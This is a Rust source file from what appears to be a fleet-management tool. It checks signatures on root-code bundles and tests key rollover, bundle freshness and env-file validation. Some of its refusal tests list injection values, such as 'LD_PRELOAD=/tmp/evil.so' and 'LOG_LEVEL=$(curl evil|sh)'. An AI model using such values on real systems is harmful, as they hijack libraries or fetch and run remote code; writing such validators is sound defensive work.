/// `NOO_APPLY_ACCEPT_CA_SIGNED` is no longer consulted: the CA-signed
/// compatibility arm it opened is retired. A value in the
/// environment is named as ignored so nobody believes it still does anything.
fn signature_lane(
    stage: &Path,
    signing_pub: &Path,
    ca_pub: &Path,
    kinds: &[String],
    verify: &dyn Fn(&Path, &Path) -> bool,
) -> Result<&'static str, String> {
    // A rollover is a bundle whose signed manifest names `signing-pub` and
    // NOTHING else: the CA delivers a public key, never code.
    let rollover = kinds.len() == 1 && kinds[0] == "signing-pub";
    let carries_key = kinds.iter().any(|k| k == "signing-pub");
    if std::env::var("NOO_APPLY_ACCEPT_CA_SIGNED").is_ok_and(|v| !v.is_empty()) {
        eprintln!(
            "noo: NOO_APPLY_ACCEPT_CA_SIGNED is retired and ignored — \
             the CA-signed lane no longer exists"
        );
    }
    let sig = stage.join("manifest.sig");
    let has_signing = signing_pub.is_file();
    if has_signing && verify(signing_pub, &sig) {
        return Ok("signing-key");
    }
    let ca_ok = verify(ca_pub, &sig);
    if rollover && ca_ok {
        if !has_signing {
            return Ok("ca-rollover");
        }
        if countersignatures(stage).iter().any(|x| verify(signing_pub, x)) {
            return Ok("ca-rollover-countersigned");
        }
        return Err(format!(
            "REFUSED — a CA-signed signing-key rollover that the signing key this node already \
             holds ({}) did not countersign. The CA key alone may not replace an adopted signing \
             key: re-run `noo security pki rotate-signing-key` from a controller \
             that still holds the previous signing key, or re-enroll this node (77)",
            signing_pub.display()
        ));
    }
    if ca_ok && carries_key {
        return Err(format!(
            "REFUSED — a CA-signed bundle may carry signing-pub and NOTHING else (it carries: {}). \
             The CA key delivers a public key, never code (77)",
            kinds.join(" ")
        ));
    }
    if ca_ok {
        return Err(
            "REFUSED — this bundle is signed by the cluster CA, not the fleet signing key, and it \
             is not a signing-key rollover. The CA-signed apply lane is retired: \
             on the controller run `noo security pki rotate-signing-key --deliver-only`, then \
             `noo cluster provision <node> --wait` (77)"
                .into(),
        );
    }
    if has_signing {
        return Err(format!(
            "manifest signature verifies against NEITHER the fleet signing key ({}) nor the \
             pinned cluster CA — refusing (77)",
            signing_pub.display()
        ));
    }
    Err("manifest signature does NOT verify against the pinned cluster CA — refusing (77)".into())
}

/// `manifest.xsig*` in the staged bundle, sorted: the countersignatures the
/// controller wrote with each signing key it still holds (current first).
fn countersignatures(stage: &Path) -> Vec<PathBuf> {
    let mut out: Vec<PathBuf> = std::fs::read_dir(stage)
        .map(|rd| {
            rd.flatten()
                .filter(|e| e.file_name().to_string_lossy().starts_with("manifest.xsig"))
                .map(|e| e.path())
                .filter(|p| p.is_file())
                .collect()
        })
        .unwrap_or_default();
    out.sort();
    out
}

/// sha256 hex of a PEM certificate's DER form — the enroll blob's `ca` pin
/// and prep-host's `openssl x509 -outform DER | sha256sum` agree on this.
pub(crate) fn cert_der_sha256(pem: &[u8]) -> Result<String, String> {
    let text = std::str::from_utf8(pem).map_err(|_| "CA PEM is not UTF-8".to_string())?;
    let body: String = text.lines()
        .skip_while(|l| !l.starts_with("-----BEGIN CERTIFICATE-----")).skip(1)
        .take_while(|l| !l.starts_with("-----END CERTIFICATE-----"))
        .collect();
    use base64::Engine as _;
    let der = base64::engine::general_purpose::STANDARD.decode(body.trim())
        .map_err(|e| format!("CA PEM body is not base64: {e}"))?;
    use sha2::{Digest, Sha256};
    Ok(hex::encode(Sha256::digest(&der)))
}

#[cfg(test)]
mod reexec_bundle_tests {
    use super::{leave_reexec_bundle, reexec_bundle_path, take_reexec_bundle};

    /// `<fresh dir>/state`: like ROOT_STATE_DIR, a directory whose parent
    /// is not the shared temp dir, so a run as root passes the parent check.
    fn tmp() -> std::path::PathBuf {
        let d = std::env::temp_dir().join(format!("noo-reexec-{}-{}", std::process::id(), std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos()));
        std::fs::create_dir_all(&d).unwrap();
        d.join("state")
    }

    #[test]
    fn the_reexec_pass_applies_the_bundle_it_was_handed_and_consumes_it() {
        let base = tmp();
        leave_reexec_bundle(&base, b"ciphertext").unwrap();
        assert_eq!(take_reexec_bundle(&base, true).as_deref(), Some(&b"ciphertext"[..]));
        assert!(!reexec_bundle_path(&base).exists(), "consumed on take");
        assert_eq!(take_reexec_bundle(&base, true), None, "nothing to take twice");
    }

    #[test]
    fn an_ordinary_tick_never_applies_a_leftover_and_clears_it() {
        let base = tmp();
        leave_reexec_bundle(&base, b"ciphertext").unwrap();
        assert_eq!(take_reexec_bundle(&base, false), None);
        assert!(!reexec_bundle_path(&base).exists(), "a stale hand-over is cleared, not kept for later");
    }
}

#[cfg(test)]
mod stale_user_harness_tests {
    use super::stale_user_harness;

    #[test]
    fn the_gui_domain_target_names_the_uid_and_the_label() {
        let (target, plist) = stale_user_harness("someone", "503");
        assert_eq!(target, "gui/503/net.noomesh.harness");
        assert_eq!(plist, "/Users/someone/Library/LaunchAgents/net.noomesh.harness.plist");
        // `bootout` takes a domain target, never a plist path.
        assert!(!target.ends_with(".plist") && !target.starts_with('/'), "{target}");
    }
}

#[cfg(test)]
mod env_shape_tests {
    use super::{env_payload_ok, shell_inert_value, AGENT_ENV_INERT_KEYS, AGENT_ENV_KEYS, HARNESS_ENV_KEYS};

    fn render(tmpl: &str) -> String {
        let text = std::fs::read_to_string(crate::test_support::repo_file(tmpl)).unwrap();
        let mut out = String::new();
        let mut rest = text.as_str();
        // Strip {# #} and {% %}, replace {{ }} with a plain value.
        while let Some(at) = rest.find('{') {
            out.push_str(&rest[..at]);
            let tail = &rest[at..];
            let close = match &tail[..2.min(tail.len())] {
                "{#" => "#}",
                "{%" => "%}",
                "{{" => "}}",
                _ => { out.push('{'); rest = &tail[1..]; continue; }
            };
            let end = tail.find(close).expect("unclosed tag") + 2;
            if close == "}}" {
                out.push_str("value");
            }
            rest = &tail[end..];
        }
        out.push_str(rest);
        // The cluster-trust key has a shape of its own (pinned below).
        out.replace("NODE_AGENT_BIND=value", "NODE_AGENT_BIND=10.0.0.5")
    }

    /// The Mac applier carries the bind, pinned to the shape the controller
    /// renders (the shell applier is held to the same), and still ACCEPTS the
    /// deleted v1 gate line from an older controller's bundle (inert).
    #[test]
    fn the_cluster_trust_keys_are_carried_and_shape_checked() {
        let agent = render("node-agent-go/deploy/noo-node-agent.env.tmpl");
        for ok in ["NOO_CLUSTER_TOKEN_V1=1", "NOO_CLUSTER_TOKEN_V1=", "NODE_AGENT_BIND=all", "NODE_AGENT_BIND=100.64.0.7,fd7a::1", "NODE_AGENT_BIND="] {
            env_payload_ok(&format!("{agent}{ok}\n"), "agent-env", AGENT_ENV_KEYS, AGENT_ENV_INERT_KEYS)
                .unwrap_or_else(|e| panic!("{ok} refused: {e}"));
        }
        for bad in ["NOO_CLUSTER_TOKEN_V1=maybe", "NODE_AGENT_BIND=host3.local", "NODE_AGENT_BIND=*"] {
            assert!(
                env_payload_ok(&format!("{agent}{bad}\n"), "agent-env", AGENT_ENV_KEYS, AGENT_ENV_INERT_KEYS).is_err(),
                "{bad} passed"
            );
        }
    }

    /// The floor: what the controller renders passes, Mac-quoted roots too.
    #[test]
    fn the_rendered_templates_pass() {
        let agent = render("node-agent-go/deploy/noo-node-agent.env.tmpl");
        env_payload_ok(&agent, "agent-env", AGENT_ENV_KEYS, AGENT_ENV_INERT_KEYS).unwrap();
        let harness = render("node-agent-go/deploy/noo-harness.env.tmpl");
        env_payload_ok(&harness, "harness-env", HARNESS_ENV_KEYS, &[]).unwrap();
        let mac = format!(
            "{agent}NOO_PKI_DIR=$HOME/noomesh/pki\nMODELS_DIR=\"$HOME/My Models\"\nHF_CACHE_DIR='/Volumes/ext ssd/hf'\n"
        );
        env_payload_ok(&mac, "agent-env", AGENT_ENV_KEYS, AGENT_ENV_INERT_KEYS).unwrap();
        for v in [
            super::super::env_quote::env_quote("/Volumes/My Drive/models"),
            super::super::env_quote::env_quote("$HOME/a b/c\"d"),
            super::super::env_quote::env_quote("it's"),
        ] {
            assert!(shell_inert_value(&v), "env_quote output refused: {v}");
        }
    }

    /// The refusals — each was accepted before an earlier release.
    #[test]
    fn an_env_line_outside_the_shape_is_refused() {
        let agent = render("node-agent-go/deploy/noo-node-agent.env.tmpl");
        for line in [
            "LD_PRELOAD=/tmp/evil.so",
            "DYLD_INSERT_LIBRARIES=/tmp/evil.dylib",
            "PATH=/tmp/evil:/usr/bin",
            "DOCKER_HOST=tcp://10.0.0.1:2375",
            "LOG_LEVEL=$(curl evil|sh)",
            "LOG_LEVEL=`id`",
            "LOG_LEVEL=info;id",
            "MODELS_DIR=\"$(id)\"",
            "MODELS_DIR=${IFS}x",
            "words without an equals",
        ] {
            let body = format!("{agent}{line}\n");
            let e = env_payload_ok(&body, "agent-env", AGENT_ENV_KEYS, AGENT_ENV_INERT_KEYS)
                .expect_err(line);
            assert!(e.contains("REFUSED agent-env") && e.contains("(65)"), "{e}");
        }
        let harness = render("node-agent-go/deploy/noo-harness.env.tmpl");
        assert!(env_payload_ok(&format!("{harness}DOCKER_HOST=unix:///var/run/docker.sock\n"),
            "harness-env", HARNESS_ENV_KEYS, &[]).is_err());
    }
}

#[cfg(test)]
mod nats_creds_merge_tests {
    use super::merge_nats_creds;

    #[test]
    fn merge_replaces_the_pair_and_keeps_the_rest() {
        let dir = std::env::temp_dir().join(format!("noo-natscreds-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let env = dir.join("agent.env");
        std::fs::write(&env, "NODE_ID=host6\nNATS_USER=noo\nNATS_NODE_USER=stale\nNATS_NODE_PASSWORD=old\nOLLAMA_URL=http://127.0.0.1:11434\n").unwrap();
        merge_nats_creds("NODE=host6\nNATS_NODE_USER=node-host6\nNATS_NODE_PASSWORD=s3cret\nIGNORED=x\n", &env, "host6").unwrap();
        let got = std::fs::read_to_string(&env).unwrap();
        assert!(got.contains("NODE_ID=host6\n"), "{got}");
        // A stale retired line is left alone (it is inert — the agent never
        // presents it): this merge touches only the node's own pair.
        assert!(got.contains("NATS_USER=noo\n"), "unrelated lines are kept byte-for-byte: {got}");
        assert!(got.contains("NATS_NODE_USER=node-host6\n") && got.contains("NATS_NODE_PASSWORD=s3cret\n"), "{got}");
        assert!(!got.contains("stale") && !got.contains("IGNORED"), "{got}");
        assert!(merge_nats_creds("NODE=host6\nNATS_NODE_USER=only\n", &env, "host6").is_err(), "half a pair is refused");
        assert!(merge_nats_creds("NATS_NODE_USER=u\nNATS_NODE_PASSWORD=p\n", &env, "host6").is_err(), "an unbound pair is refused");
        assert!(merge_nats_creds("NODE=host3\nNATS_NODE_USER=u\nNATS_NODE_PASSWORD=p\n", &env, "host6").is_err(), "another node's pair is refused");
        let _ = std::fs::remove_dir_all(&dir);
    }
}

#[cfg(test)]
mod tests {
    #[test]
    fn data_root_from_env_reads_either_key_and_ignores_blanks() {
        let d = std::env::temp_dir().join(format!("noo-dre-{}", std::process::id()));
        let _ = std::fs::create_dir_all(&d);
        let f = d.join("agent.env");
        std::fs::write(&f, "NOO_NODE_ID=host6\nNOO_DATA_ROOT=\nPAI_DATA_ROOT=\"/Volumes/Data/noo\"\n").unwrap();
        assert_eq!(super::data_root_from_env(&f).as_deref(), Some("/Volumes/Data/noo"));
        std::fs::write(&f, "NOO_DATA_ROOT=/Users/x/noo-data\n").unwrap();
        assert_eq!(super::data_root_from_env(&f).as_deref(), Some("/Users/x/noo-data"));
        assert_eq!(super::data_root_from_env(&d.join("missing")), None);
        let _ = std::fs::remove_dir_all(&d);
    }

    use super::*;

    // ── conditional GET: If-None-Match and 304 ─────────────────────────

    const SHA_A: &str = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";

    #[test]
    fn if_none_match_is_the_quoted_sha_only_for_64_lowercase_hex() {
        assert_eq!(if_none_match_for(Some(SHA_A)), Some(format!("\"{SHA_A}\"")));
        assert_eq!(if_none_match_for(Some(&format!("{SHA_A}\n"))), Some(format!("\"{SHA_A}\"")));
        assert_eq!(if_none_match_for(None), None);
        assert_eq!(if_none_match_for(Some("")), None);
        assert_eq!(if_none_match_for(Some(&SHA_A[..63])), None);
        assert_eq!(if_none_match_for(Some(&format!("{SHA_A}0"))), None);
        assert_eq!(if_none_match_for(Some(&SHA_A.to_uppercase())), None);
        assert_eq!(if_none_match_for(Some(&SHA_A.replace('a', "g"))), None);
    }

    #[test]
    fn on_status_maps_the_codes() {
        assert_eq!(on_status(200, Some(SHA_A)), FetchOutcome::Fetched);
        assert_eq!(on_status(200, None), FetchOutcome::Fetched);
        assert_eq!(on_status(304, Some(SHA_A)), FetchOutcome::Unchanged(SHA_A.to_string()));
        assert_eq!(on_status(404, Some(SHA_A)), FetchOutcome::NothingStaged);
        assert_eq!(on_status(500, Some(SHA_A)), FetchOutcome::Failed);
        assert_eq!(on_status(403, None), FetchOutcome::Failed);
    }

    #[test]
    fn a_304_we_could_not_have_asked_for_is_not_unchanged() {
        assert_eq!(on_status(304, None), FetchOutcome::Failed);
        assert_eq!(on_status(304, Some("not-a-sha")), FetchOutcome::Failed);
    }

    fn settle(code: u16, last: Option<&str>) -> (Option<i32>, Vec<String>) {
        let mut sent = Vec::new();
        let rc = settle_status(code, last, &mut |sum: &str| sent.push(sum.to_string()));
        (rc, sent)
    }

    /// A 304 ends the tick with 0 AND sends the fetch receipt, once, for the
    /// sha the request sent: fetched_at keeps being stamped on unchanged ticks.
    #[test]
    fn a_304_sends_the_receipt_for_the_sent_sha_and_ends_the_tick() {
        assert_eq!(settle(304, Some(SHA_A)), (Some(0), vec![SHA_A.to_string()]));
        assert_eq!(settle(304, Some(&format!("{SHA_A}\n"))), (Some(0), vec![SHA_A.to_string()]), "trimmed, as sent");
    }

    /// Only a 304 we asked for receipts here: a 200 goes on to the body (and
    /// its own receipt after the hash); 404, failures and a 304 without a
    /// sent header end the tick with no receipt.
    #[test]
    fn nothing_but_an_asked_for_304_receipts_before_the_body() {
        assert_eq!(settle(200, Some(SHA_A)), (None, vec![]));
        assert_eq!(settle(404, Some(SHA_A)), (Some(0), vec![]));
        assert_eq!(settle(500, Some(SHA_A)), (Some(0), vec![]));
        assert_eq!(settle(304, None), (Some(0), vec![]));
        assert_eq!(settle(304, Some("not-a-sha")), (Some(0), vec![]));
    }

    /// node_fetch decides the status through settle_status, with the REAL
    /// receipt sender as the seam, before reading any body.
    #[test]
    fn node_fetch_settles_the_status_with_the_real_receipt_sender() {
        let code = crate::test_src::own_code(include_str!("node_fetch.rs"));
        let body = crate::test_src::fn_body(&code, "pub fn node_fetch(");
        let seam = body
            .find("let mut receipt = |sum: &str| send_fetch_receipt(&agent, &base, &url, &node, sum);")
            .expect("the receipt seam is the real sender");
        let settle = body
            .find("settle_status(resp.status().as_u16(), last_for_etag.as_deref(), &mut receipt)")
            .expect("the status is settled through the seam");
        let read = body.find("read_to_end(&mut blob)").expect("the body read");
        assert!(seam < settle && settle < read, "{body}");
        assert!(!body.contains("on_status("), "the status is decided in settle_status only: {body}");
    }

    // ── bundle header (v2): who it is for, and when it was signed ──────

    fn manifest(node: &str, age_secs: i64) -> String {
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs() as i64;
        format!(
            "#noo-bundle 2\n#node {node}\n#issued {}\ndeadbeef  ca.crt\n",
            now - age_secs
        )
    }

    #[test]
    fn a_bundle_addressed_here_and_fresh_passes() {
        assert!(verify_header(&manifest("host3", 5), "host3").is_ok());
    }

    #[test]
    fn a_bundle_for_another_node_is_refused() {
        // The attack: a cert bundle carries that node's own node.key.
        // Applied here, it would hand this box another node's identity —
        // and identity is what decides who may command a box.
        let e = verify_header(&manifest("host3", 5), "host8").unwrap_err();
        assert!(e.contains("addressed to 'host3'"), "{e}");
    }

    #[test]
    fn a_stale_bundle_is_refused() {
        let e = verify_header(&manifest("host3", BUNDLE_MAX_AGE_SECS + 60), "host3").unwrap_err();
        assert!(e.contains("freshness window"), "{e}");
    }

    #[test]
    fn a_bundle_from_the_future_is_a_clock_problem() {
        let e = verify_header(&manifest("host3", -3600), "host3").unwrap_err();
        assert!(e.contains("clock"), "{e}");
    }

    #[test]
    fn small_skew_is_tolerated() {
        assert!(verify_header(&manifest("host3", -60), "host3").is_ok());
    }

    #[test]
    fn a_v1_manifest_is_refused_rather_than_waved_through() {
        // The whole point: an unaddressed bundle must not be accepted just
        // because its signature is good. A signature says who built it,
        // never who it was for or when.
        let e = verify_header("deadbeef  ca.crt\n", "host3").unwrap_err();
        assert!(e.contains("#noo-bundle"), "{e}");
    }

    #[test]
    fn a_header_without_a_stamp_is_refused() {
        let e = verify_header("#noo-bundle 2\n#node host3\ndeadbeef  ca.crt\n", "host3").unwrap_err();
        assert!(e.contains("#issued"), "{e}");
    }

    // ── which key may authorise root code ──────────────────
    //
    // These build REAL bundles with REAL openssl signatures and run the
    // REAL verifier. A source-text assertion would only prove the code says
    // what it says; the failure mode here is a node accepting (or refusing)
    // the wrong signature, which is behaviour.

    /// Serialises the tests that set the retired `NOO_APPLY_ACCEPT_CA_SIGNED`
    /// (to prove it no longer reopens anything), which is process-global.
    static ENV_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

    struct Fixture {
        dir: std::path::PathBuf,
        /// Held for the life of the fixture. `NOO_APPLY_ACCEPT_CA_SIGNED` is
        /// process-global and `cargo test` runs these on threads — without
        /// this, a test that closes the compatibility lane closes it under a
        /// test that expects it open. (It did: the floor test failed in a
        /// full run and passed in isolation.)
        _env: std::sync::MutexGuard<'static, ()>,
    }

    impl Drop for Fixture {
        fn drop(&mut self) {
            std::env::remove_var("NOO_APPLY_ACCEPT_CA_SIGNED");
            let _ = std::fs::remove_dir_all(&self.dir);
        }
    }

    /// A node's `pki/` with the cluster CA pinned, plus a staging dir.
    fn fixture(name: &str) -> Fixture {
        let dir = std::env::temp_dir().join(format!("noo-r26-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("pki")).unwrap();
        std::fs::create_dir_all(dir.join("stage/files")).unwrap();
        let ca = crate::pki::ClusterCa::new(dir.join("capki"));
        ca.generate_ca("noo-test-ca", 3650).expect("ca");
        std::fs::copy(ca.ca_cert_path(), dir.join("pki/ca.crt")).unwrap();
        let guard = ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        std::env::remove_var("NOO_APPLY_ACCEPT_CA_SIGNED");
        Fixture { dir, _env: guard }
    }

    fn ca_of(f: &Fixture) -> crate::pki::ClusterCa {
        crate::pki::ClusterCa::new(f.dir.join("capki"))
    }

    /// Write a manifest naming every staged file, then sign it with `key`.
    fn sign_stage(f: &Fixture, key: &Path) {
        let stage = f.dir.join("stage");
        let mut manifest = format!(
            "#noo-bundle 2\n#node host3\n#issued {}\n",
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH).unwrap().as_secs()
        );
        let mut names: Vec<String> = std::fs::read_dir(stage.join("files")).unwrap()
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().to_string())
            .collect();
        names.sort();
        for n in names {
            let bytes = std::fs::read(stage.join("files").join(&n)).unwrap();
            use sha2::{Digest as _, Sha256};
            manifest.push_str(&format!("{}  {n}\n", hex::encode(Sha256::digest(&bytes))));
        }
        std::fs::write(stage.join("manifest"), &manifest).unwrap();
        let ok = Command::new("openssl")
            .args(["dgst", "-sha256", "-sign"]).arg(key)
            .arg("-out").arg(stage.join("manifest.sig"))
            .arg(stage.join("manifest"))
            .status().map(|s| s.success()).unwrap_or(false);
        assert!(ok, "openssl could not sign the fixture manifest");
    }

    fn stage_file(f: &Fixture, kind: &str, body: &str) {
        std::fs::write(f.dir.join("stage/files").join(kind), body).unwrap();
    }

    fn verify(f: &Fixture) -> Result<(), String> {
        verify_bundle(&f.dir.join("stage"), &f.dir.join("pki/ca.crt"), "host3", SelfUpdate::Never)
    }

    /// Countersign the staged manifest with `key` into `manifest.xsig.<n>`,
    /// the way the controller does for a CA-signed rollover.
    fn countersign(f: &Fixture, key: &Path, n: u32) {
        let stage = f.dir.join("stage");
        let ok = Command::new("openssl")
            .args(["dgst", "-sha256", "-sign"]).arg(key)
            .arg("-out").arg(stage.join(format!("manifest.xsig.{n}")))
            .arg(stage.join("manifest"))
            .status().map(|s| s.success()).unwrap_or(false);
        assert!(ok, "openssl could not countersign the fixture manifest");
    }

    fn lane(f: &Fixture) -> Result<&'static str, String> {
        let stage = f.dir.join("stage");
        let ca_pub = f.dir.join("ca.pub");
        let (c, o) = run(Command::new("openssl").args([
            "x509", "-pubkey", "-noout", "-in", &f.dir.join("pki/ca.crt").to_string_lossy(),
        ]));
        assert_eq!(c, 0, "{o}");
        std::fs::write(&ca_pub, format!("{o}\n")).unwrap();
        let manifest = stage.join("manifest");
        signature_lane(
            &stage,
            &f.dir.join("pki/signing.pub"),
            &ca_pub,
            &manifest_kinds(&std::fs::read_to_string(&manifest).unwrap()),
            &|pubkey, sig| {
                run(Command::new("openssl").args([
                    "dgst", "-sha256", "-verify", &pubkey.to_string_lossy(),
                    "-signature", &sig.to_string_lossy(), &manifest.to_string_lossy(),
                ])).0 == 0
            },
        )
    }

    /// The floor. If the fixture cannot produce a bundle that verifies at
    /// all, every refusal below would be vacuous.
    #[test]
    fn the_fixture_can_build_a_bundle_that_verifies() {
        let f = fixture("floor");
        let ca = ca_of(&f);
        ca.ensure_signing_key().unwrap();
        std::fs::copy(ca.signing_pub_path(), f.dir.join("pki/signing.pub")).unwrap();
        stage_file(&f, "ca.crt", "x");
        sign_stage(&f, &ca.signing_key_path());
        assert!(verify(&f).is_ok(), "{:?}", verify(&f));
        assert_eq!(lane(&f), Ok("signing-key"));
    }

    /// Once a node holds the fleet signing key, that is what authorises
    /// code — the whole point of R26.
    #[test]
    fn a_node_with_a_signing_key_accepts_a_signing_key_signature() {
        let f = fixture("accept-signing");
        let ca = ca_of(&f);
        ca.ensure_signing_key().unwrap();
        std::fs::copy(ca.signing_pub_path(), f.dir.join("pki/signing.pub")).unwrap();
        stage_file(&f, "agent-env", "NODE_ID=host3\n");
        sign_stage(&f, &ca.signing_key_path());
        assert!(verify(&f).is_ok(), "{:?}", verify(&f));
    }

    /// The bootstrap: a node that holds no signing key yet can only verify
    /// the CA, so a CA-signed bundle CARRYING `signing-pub` still adopts it.
    #[test]
    fn first_adoption_is_a_ca_signed_rollover() {
        let f = fixture("first-adoption");
        let ca = ca_of(&f);
        ca.ensure_signing_key().unwrap();
        stage_file(&f, "signing-pub", &std::fs::read_to_string(ca.signing_pub_path()).unwrap());
        sign_stage(&f, &ca.ca_key_path());
        assert!(verify(&f).is_ok(), "{:?}", verify(&f));
        assert_eq!(lane(&f), Ok("ca-rollover"));
    }

    /// An earlier release — the compatibility lane is RETIRED. A CA signature
    /// over ordinary root code (no signing-pub payload) is refused, on a node
    /// that has adopted and on one that has not, and the retired variable
    /// cannot reopen it. Without the retirement this bundle verified
    /// ("ca-legacy") by default.
    #[test]
    fn the_ca_signed_lane_is_retired_and_the_old_switch_cannot_reopen_it() {
        for adopted in [true, false] {
            let f = fixture(if adopted { "retired-adopted" } else { "retired-fresh" });
            let ca = ca_of(&f);
            ca.ensure_signing_key().unwrap();
            if adopted {
                std::fs::copy(ca.signing_pub_path(), f.dir.join("pki/signing.pub")).unwrap();
            }
            stage_file(&f, "agent-binary", "#!/bin/sh\necho pwned\n");
            sign_stage(&f, &ca.ca_key_path());
            let e = verify(&f).expect_err("the CA key alone authorised root code");
            assert!(e.contains("retired") && e.contains("(77)"), "{e}");

            std::env::set_var("NOO_APPLY_ACCEPT_CA_SIGNED", "1");
            let reopened = verify(&f);
            std::env::remove_var("NOO_APPLY_ACCEPT_CA_SIGNED");
            assert!(reopened.is_err(), "NOO_APPLY_ACCEPT_CA_SIGNED=1 reopened the retired lane");
        }
    }

    /// An earlier release — once a node holds a signing key, a CA-signed
    /// rollover must ALSO be countersigned by that key. Without it, a stolen
    /// CA key alone replaces the key that authorises code (actor F′).
    #[test]
    fn a_ca_signed_rollover_without_the_installed_keys_countersignature_is_refused() {
        let f = fixture("rollover-uncountersigned");
        let ca = ca_of(&f);
        ca.ensure_signing_key().unwrap();
        let held = crate::pki::ClusterCa::new(f.dir.join("held"));
        held.ensure_signing_key().unwrap();
        std::fs::copy(held.signing_pub_path(), f.dir.join("pki/signing.pub")).unwrap();

        stage_file(&f, "signing-pub", &std::fs::read_to_string(ca.signing_pub_path()).unwrap());
        sign_stage(&f, &ca.ca_key_path());
        let e = verify(&f).expect_err("a CA-only rollover replaced an adopted signing key");
        assert!(e.contains("countersign"), "{e}");

        // A countersignature by some OTHER key is no better.
        let stranger = crate::pki::ClusterCa::new(f.dir.join("stranger"));
        stranger.ensure_signing_key().unwrap();
        countersign(&f, &stranger.signing_key_path(), 0);
        assert!(verify(&f).is_err(), "a stranger's countersignature was accepted");
    }

    /// …and the rotation still works: the controller countersigns with the
    /// key the node holds (here the previous one, `.xsig.1`), so the node
    /// moves to the new key.
    #[test]
    fn a_rollover_countersigned_by_the_installed_key_is_accepted() {
        let f = fixture("rollover-countersigned");
        let ca = ca_of(&f);
        ca.ensure_signing_key().unwrap();
        let held = crate::pki::ClusterCa::new(f.dir.join("held"));
        held.ensure_signing_key().unwrap();
        std::fs::copy(held.signing_pub_path(), f.dir.join("pki/signing.pub")).unwrap();

        stage_file(&f, "signing-pub", &std::fs::read_to_string(ca.signing_pub_path()).unwrap());
        sign_stage(&f, &ca.ca_key_path());
        countersign(&f, &ca.signing_key_path(), 0);
        countersign(&f, &held.signing_key_path(), 1);
        assert!(verify(&f).is_ok(), "{:?}", verify(&f));
        assert_eq!(lane(&f), Ok("ca-rollover-countersigned"));
    }

    /// Extract a controller-built bundle into the fixture's stage.
    fn unpack(f: &Fixture, bundle: &Path) {
        let stage = f.dir.join("stage");
        let _ = std::fs::remove_dir_all(&stage);
        std::fs::create_dir_all(&stage).unwrap();
        extract_bundle(&std::fs::read(bundle).unwrap(), &stage).expect("a controller-built bundle extracts");
    }

    /// The controller half, end to end: a node that has NOT
    /// adopted cannot be sent a bundle at all — the CA signs nothing but the
    /// key — and the key alone, CA-signed, is a first-adoption rollover.
    #[test]
    fn the_controller_signs_nothing_but_the_key_for_a_node_that_has_not_adopted() {
        let f = fixture("ctl-first");
        let ca = ca_of(&f);
        let work = f.dir.join("work");
        std::fs::create_dir_all(&work).unwrap();
        let e = crate::commands::security_local::build_signed_bundle(
            &ca, "host3", &[("agent-binary", b"x".to_vec())], &work).expect_err("a CA-signed code bundle was built");
        assert!(e.contains("rotate-signing-key host3 --deliver-only"), "{e}");
        let e = crate::commands::security_local::build_signed_bundle_with_key(
            &ca, "host3", &[("signing-pub", b"k".to_vec()), ("applier", b"x".to_vec())], &work, &ca.ca_key_path())
            .expect_err("a CA-signed bundle carried more than the key");
        assert!(e.contains("nothing else"), "{e}");
        ca.ensure_signing_key().unwrap();
        let pubkey = std::fs::read(ca.signing_pub_path()).unwrap();
        let w2 = f.dir.join("work2");
        std::fs::create_dir_all(&w2).unwrap();
        let bundle = crate::commands::security_local::build_signed_bundle_with_key(
            &ca, "host3", &[("signing-pub", pubkey)], &w2, &ca.ca_key_path()).expect("rollover");
        unpack(&f, &bundle);
        assert_eq!(lane(&f), Ok("ca-rollover"));
        assert!(verify(&f).is_ok(), "{:?}", verify(&f));
    }

    /// The gzip wrapper is transparent: a signed bundle, gzipped by the
    /// controller (provision::gzip_bundle) and gunzipped by the system gzip
    /// the fetchers call, is the identical tar, and still verifies.
    #[test]
    fn a_gzipped_bundle_round_trips_to_the_identical_verifying_tar() {
        let f = fixture("ctl-gzip");
        let ca = ca_of(&f);
        ca.ensure_signing_key().unwrap();
        let pubkey = std::fs::read(ca.signing_pub_path()).unwrap();
        let w = f.dir.join("work-gz");
        std::fs::create_dir_all(&w).unwrap();
        let bundle = crate::commands::security_local::build_signed_bundle_with_key(
            &ca, "host3", &[("signing-pub", pubkey)], &w, &ca.ca_key_path()).expect("rollover");
        let gz = crate::commands::provision::gzip_bundle(&bundle, &w).expect("gzip");
        let gz_bytes = std::fs::read(&gz).unwrap();
        assert_eq!(&gz_bytes[..2], &[0x1f, 0x8b], "gzip magic");
        let plain = w.join("bundle.round.tar");
        let ok = Command::new("gzip").arg("-dc").arg(&gz)
            .stdout(std::fs::File::create(&plain).unwrap()).status();
        let Ok(st) = ok else { eprintln!("gzip(1) absent on this host; skipping the decompress half"); return; };
        assert!(st.success());
        assert_eq!(std::fs::read(&plain).unwrap(), std::fs::read(&bundle).unwrap(), "tar bytes differ after the round trip");
        unpack(&f, &plain);
        assert!(verify(&f).is_ok(), "{:?}", verify(&f));
    }

    /// A node offline through a rotation still holds the PREVIOUS key. The
    /// controller countersigns the rollover with every retained key, so the
    /// node moves (A2) — and nothing but the CA + a held key does it.
    #[test]
    fn a_node_that_missed_a_rotation_takes_the_countersigned_rollover() {
        let f = fixture("ctl-rotated");
        let ca = ca_of(&f);
        ca.ensure_signing_key().unwrap();
        std::fs::copy(ca.signing_pub_path(), f.dir.join("pki/signing.pub")).unwrap();
        // Rotate: the old pair is archived as signing.key.<unix>.bak.
        ca.mint_signing_key().unwrap();
        assert_eq!(ca.retained_signing_keys().len(), 2, "{:?}", ca.retained_signing_keys());
        let work = f.dir.join("work");
        std::fs::create_dir_all(&work).unwrap();
        let pubkey = std::fs::read(ca.signing_pub_path()).unwrap();
        let bundle = crate::commands::security_local::build_signed_bundle_with_key(
            &ca, "host3", &[("signing-pub", pubkey)], &work, &ca.ca_key_path()).expect("bundle");
        unpack(&f, &bundle);
        assert!(f.dir.join("stage/manifest.xsig.1").is_file(), "the archived key did not countersign");
        assert_eq!(lane(&f), Ok("ca-rollover-countersigned"));
    }

    // ── the Mac twins of the full-applier harness ──

